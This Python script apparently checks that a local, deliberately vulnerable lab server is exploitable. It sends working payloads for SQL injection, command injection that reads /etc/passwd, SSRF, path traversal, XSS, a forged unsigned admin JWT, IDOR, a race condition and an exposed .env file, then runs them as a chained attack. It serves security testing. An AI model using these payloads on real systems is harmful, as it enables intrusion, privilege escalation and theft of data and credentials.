"""在 WSL Linux 上跑完整 8 场景 + 组合链（真站）。

这是"补齐后的全量验证"。
"""

import json
import sys
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8766"


def get(p, t=15):
    try:
        r = urllib.request.urlopen(BASE + p, timeout=t)
        return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:70]


def post(p, body="", headers=None, t=15):
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(BASE + p, data=body.encode(), headers=h, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=t)
        return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:70]


def stats():
    c, b = get("/stats")
    return json.loads(b) if c == 200 else {}


RESULTS = []


def check(name, ok, ev):
    RESULTS.append({"name": name, "ok": ok, "evidence": ev})
    print("  %-6s %-14s %s" % ("PASS" if ok else "FAIL", name, ev[:70]))


print("=" * 70)
print("全 9 场景真站攻击（WSL Linux /bin/sh）")
print("=" * 70)

# W1 SQLi
c, b = get("/sqli?q=" + urllib.parse.quote("1 OR 1=1"))
leak = []
try:
    leak = json.loads(b)
except Exception:
    pass
check("W1 sqli", len(leak) >= 3, "rows=%d %s" % (len(leak), leak[:3]))

# W3 CMDi
c, b = get("/ping?host=" + urllib.parse.quote("x; cat /etc/passwd", safe=""))
check("W3 cmdi", "root:" in b, b.strip()[:60])

# W5 SSRF
c, b = get("/ssrf?url=" + urllib.parse.quote("http://127.0.0.1:8766/health", safe=""))
check("W5 ssrf", c == 200 and "ok" in b, b[:40])

# W6/W7 路径穿越 + 任意文件读
c, b = get("/file?name=" + urllib.parse.quote("._secret/flag.txt", safe=""))
if "FLAG" not in b:
    c, b = get("/file?name=" + urllib.parse.quote("../tmp/target_files/_secret/flag.txt", safe=""))
check("W6/7 fileread", "FLAG" in b, b.strip()[:40])

# W9 XSS
before = stats().get("xss", 0)
get("/search?q=" + urllib.parse.quote("<img src=x onerror=alert(1)>", safe=""))
check("W9 xss", stats().get("xss", 0) > before, "counter %d->%d" % (before, stats().get("xss", 0)))

# W12 JWT
import base64


def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()


tok = b64({"alg": "none"}) + "." + b64({"uid": 1, "role": "admin"}) + "."
c, b = post("/auth", "", {"Authorization": "Bearer " + tok})
check("W12 jwt", c == 200 and "true" in b, b[:50])

# W14 IDOR
c, b = get("/user/2")
check("W14 idor", c == 200 and "bob" in b, b[:50])

# W17 竞态
import concurrent.futures
before = stats().get("race", 0)


def buy(_):
    return post("/buy", json.dumps({"item": 1, "qty": 2}))[0]


with concurrent.futures.ThreadPoolExecutor(10) as ex:
    list(ex.map(buy, range(10)))
check("W17 race", stats().get("race", 0) > before, "oversold %d->%d" % (before, stats().get("race", 0)))

# W18 信息泄露
c, b = get("/static/.env")
check("W18 infoleak", c == 200 and "PASSWORD" in b, b.strip()[:50])

print("=" * 70)
ok = sum(1 for r in RESULTS if r["ok"])
print("场景命中: %d/%d" % (ok, len(RESULTS)))

# 组合链
print()
print("=" * 70)
print("组合攻击链")
print("=" * 70)
chain = []

c, b = get("/static/.env")
chain.append(("① 侦察：读 .env", c == 200 and "PASSWORD" in b, b.strip()[:40]))
print("  %s %s %s" % ("PASS" if chain[-1][1] else "FAIL", chain[-1][0], chain[-1][2]))

c, b = get("/sqli?q=" + urllib.parse.quote("1 OR 1=1"))
rows = []
try:
    rows = json.loads(b)
except Exception:
    pass
chain.append(("② 打点：SQLi 全表", len(rows) >= 3, str(rows[:3])))
print("  %s %s %s" % ("PASS" if chain[-1][1] else "FAIL", chain[-1][0], chain[-1][2]))

tid = rows[1][0] if len(rows) > 1 else 2
c, b = get("/user/%d" % tid)
chain.append(("③ 越权：IDOR", c == 200 and "data" in b, b[:40]))
print("  %s %s %s" % ("PASS" if chain[-1][1] else "FAIL", chain[-1][0], chain[-1][2]))

c, b = post("/auth", "", {"Authorization": "Bearer " + tok})
chain.append(("④ 提权：伪造 admin", c == 200 and "true" in b, b[:40]))
print("  %s %s %s" % ("PASS" if chain[-1][1] else "FAIL", chain[-1][0], chain[-1][2]))

c, b = get("/ping?host=" + urllib.parse.quote("x; id", safe=""))
chain.append(("⑤ 收口：命令执行", "uid=" in b, b.strip()[:40]))
print("  %s %s %s" % ("PASS" if chain[-1][1] else "FAIL", chain[-1][0], chain[-1][2]))

cok = sum(1 for x in chain if x[1])
print("=" * 70)
print("链条: %d/%d %s" % (cok, len(chain), "攻破" if cok == len(chain) else ""))

out = {"scenes": RESULTS, "chain": [{"step": s, "ok": o, "ev": e} for s, o, e in chain]}
open("/tmp/atk/linux_full.json", "w").write(json.dumps(out, ensure_ascii=False, indent=1))
print("\n-> /tmp/atk/linux_full.json")
